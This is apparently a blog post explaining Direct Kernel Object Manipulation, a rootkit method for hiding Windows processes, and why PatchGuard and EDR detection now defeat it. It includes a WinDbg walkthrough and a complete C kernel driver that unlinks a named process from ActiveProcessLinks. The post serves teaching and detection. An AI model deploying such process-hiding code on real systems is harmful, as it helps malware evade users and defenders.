---
title: "How DKOM works and why it doesn't anymore"
date: 2026-12-21
description: "explanation of how DKOM works, including manual windbg walkthrough and c driver"
---


### Table of Contents

1. Intro
2. Theory
3. walking and unlinking in windbg
4. C-Driver
5. PatchGuard & Detection
6. Conclusion



### Intro

DKOM is short for Direct Kernel Object Manipulation and is a common windows rootkit technique, where the goal is to manipulate kernel data structures to hide process's, drivers or other objects from tools that rely on these kernel data structures.
The windows kernel maintains a double-linked list of all running processes. Every tool that enumerates processes like task manager, EnumProcesses or even WinDbg walks this list.
By unlinking a process from this list it becomes invisible to these tools, while still running normally. 
However this technique has heavy limitations today, especially when it comes to modern detection mechanisms. 


### Theory 

To understand DKOM we first need to look at three things: `_EPROCESS`, `ActiveProcessLinks`, `_LIST_ENTRY` (Flink/Blink).

`_EPROCESS` is the internal kernel structure, that holds all the important information about a process. In WinDbg it looks like this:

![windbg eprocess](windbg_eprocess.png)

As you can see there is interesting information stored here, like the FileName, the ProcessId or the `ActiveProcessLinks` at offset `0x1d8`. 

`ActiveProcessLinks` is a field in the `_EPROCESS` structure. It is a doubly-linked list (`_LIST_ENTRY`), which means every process is connected to both of it's neighbours. The `ActiveProcessLinks` holds two pointers. The first one is called Flink, it points to the `ActiveProcessLinks` address in `_EPROCESS` of the NEXT process. The second pointer is called Blink and it points to the `ActiveProcessLinks` address in `_EPROCESS` of the previous process. 
The following graphic illustrates this:

![flink blink](flink_blink.png)

The graphic only shows 3 processes, a true linked list consists of significantly more processes and forms a circular chain. The last process's `Flink` points back to the first, and the first process's `Blink` points back to the last.


### walking and unlinking in windbg

To unlink the process we just need to manipulate the previous process's Flink and the next process's blink. In our example we want to unlink explorer.exe, so we have to manipulate the `userinit.exe`'s Flink to point to the `svchost.exe`'s `ActiveProcessLinks` and the `svchost.exe`'s Blink to the `userinit.exe`'s `ActiveProcessLinks`. 

To do this we first need to find the process, the windbg command for that is: `!process 0 0 <name of the process>` in our case `!process 0 0 explorer.exe`. 
The output should look similar to this:

![find process](find_process.png)

After that we dump the`_EPROCESS` with `dt nt!_EPROCESS <addr>`. 

![dump eprocess](dump_eprocess.png)


This is the important line: 
`+0x1d8 ActiveProcessLinks : _LIST_ENTRY [ 0xffffd10f74758258 - 0xffffd10f74767258 ]`

As you can see the first address (`0xffffd10f74758258`) is the Flink and the second one (`0xffffd10f74767258`) the Blink.

We now want to find the two neighbours. We can do this by calculating the Flink and the Blink addresses with `-0x1d8` (the offset from `ActiveProcessLinks`). We need to do this because the `dt` command in WinDbg needs the base address of the `_EPROCESS` structure. With the Flink or Blink address minus the offset of the `ActiveProcessLinks` we get the base and can dump the `_EPROCESS` easily. 
In my case it looks as follows:

svchost.exe
![flink eprocess dump](flink_eprocess_dump.png)


userinit.exe
![blink eprocess dump](blink_eprocess_dump.png)

Now we want to unlink the explorer.exe process. So we want to overwrite the Flink pointer of userinit.exe with the address of the `ActiveProcessLinks` from svchost.exe, this makes userinit skip over explorer and point directly to svchost.

And we want to overwrite the Blink pointer from svchost.exe with the address of `ActiveProcessLinks` from userinit.exe, this makes svchost skip over explorer when looking backwards.

In windbg we can edit a pointer with the `eq` command (short for `edit quadword`, which is 8 bytes). 

![unlink process](unlink_process.png)

Afterwards you can verify with `!process 0 0 explorer.exe`. WinDbg will return nothing because explorer.exe has been unlinked from the list. The process continues to execute normally, but is now invisible to any tool that relies on the `ActiveProcessLinks` chain.


### C-Driver

In C, the procedure is quite similar to WinDbg. First, we get a pointer to the current process's `_EPROCESS` structure using `PsGetCurrentProcess()`. From there, we add the offset to reach `ActiveProcessLinks`, then walk the linked list by following each Flink until we find our target. Once found, the unlink is the same two pointer writes we did manually.
The offsets used in this example are specific to the Windows build I tested. I hard coded them because the focus is on the technique itself, so make sure you retrieve the offsets dynamically or adjust them using Windbg for your specific build.

The full C Driver looks like this:

```c
#include <ntddk.h>

#define ACTIVEPROCESSLINKS_OFFSET 0x1d8   // build specific
#define IMAGEFILENAME_OFFSET 0x338        // build specific

void DriverUnload(PDRIVER_OBJECT DriverObject) {
	UNREFERENCED_PARAMETER(DriverObject);
	DbgPrint("[DKOM] Driver unloaded\n");

}

NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {
	UNREFERENCED_PARAMETER(RegistryPath);
	DriverObject->DriverUnload = DriverUnload;

	DbgPrint("[DKOM] Driver loaded\n");

	PEPROCESS current_process = PsGetCurrentProcess();   // pointer to the _EPROCESS structure

	PLIST_ENTRY current_list = (PLIST_ENTRY)((ULONG_PTR)current_process + ACTIVEPROCESSLINKS_OFFSET);  // finding list with base + offset

	PLIST_ENTRY entry = current_list->Flink;  // flink pointer

	// looping through all processes
	while (entry != current_list) { 
		PEPROCESS base = (PEPROCESS)((ULONG_PTR)entry - ACTIVEPROCESSLINKS_OFFSET); // finding base again
		
		PCHAR image_file_name = (PCHAR)((ULONG_PTR)base + IMAGEFILENAME_OFFSET);   // finding imagefilename

		if (_stricmp(image_file_name, "explorer.exe") == 0) {   // Check if the image filename is the one you're looking for
			DbgPrint("[DKOM] Found: %s\n", image_file_name);
			DbgPrint("[DKOM] Start unlinking...\n");

			PLIST_ENTRY prev = entry->Blink;   
			PLIST_ENTRY next = entry->Flink;  
			
			// Overwriting (same as the eq command in windbg)
			prev->Flink = next;        
			next->Blink = prev;

			entry->Flink = entry;
			entry->Blink = entry;
			 
			DbgPrint("[DKOM] Unlinked!\n");
			break;


		}

		entry = entry->Flink;
	}
	return STATUS_SUCCESS;
}
```



### PatchGuard & Detection

If you tested the C driver above (obv. with testsigning on) or the WinDbg manual patch (recommended) you maybe realized that you got a BSOD, with the error code `CRITICAL_STRUCTURE_CORRUPTION` (BugCode: 0x109). This is the KernelPatchProtection.(PatchGuard)
PatchGuard is a kernel patch protection feature that is active in 64-bit versions of Windows.
It's a security feature designed to ensure code integrity in the kernel. Modifying kernel structures such as `ActiveProcessLinks` can trigger a bug check, although the exact checks and timing are implementation details. In other words, it's meant to prevent exactly what DKOM and other techniques, that modifies some kind of kernel structures do. 


PatchGuard is the loud failure mode. The quiet one is detection, and it's the real reason this technique **alone** is dead.(can still be useful in combination with other techniques). `ActiveProcessLinks` is only one way to enumerate processes. Anything that checks the process against another authority sees straight through the unlink. The `PspCidTable` still maps it's PID to it's `EPROCESS`, so, a specific tool can simply scan through the`PspCidTable` and get a list of all hidden processes. Another detection points is the threads of the "hidden" process, that are still running. Each thread points back to it's `EPROCESS` therefore the process can easily be exposed via it's threads. And my last point is, that many EDR solutions use kernel process notification callbacks, such as `PsSetCreateProcessNotifyRoutineEx`, to track process creation and termination independently of the ActiveProcessLinks list. This means that unlinking a process does not erase the telemetry already collected about it. Combined with other sources of kernel telemetry, this makes simple DKOM based hiding relatively easy to detect.



### Conclusion

DKOM is a relatively old technique that is primarily useful for tricking the human eye. While it can make a process disappear from the Windows Task Manager, it's effectiveness beyond that is rather limited. Most technical detection mechanisms, including EDR's and traditional forensic tools (at least I hope forensics use them), can still detect the hidden process.

On top of that, PatchGuard actively monitors critical kernel structures and helps protect them against unauthorized modifications, including manipulations of `ActiveProcessLinks`.
In my opinion, DKOM is only useful today when combined with other techniques. On it's own, it is pretty much dead.

I hope you enjoyed the article and the critical look at this technique. If you did, I'd appreciate it if you shared the article!
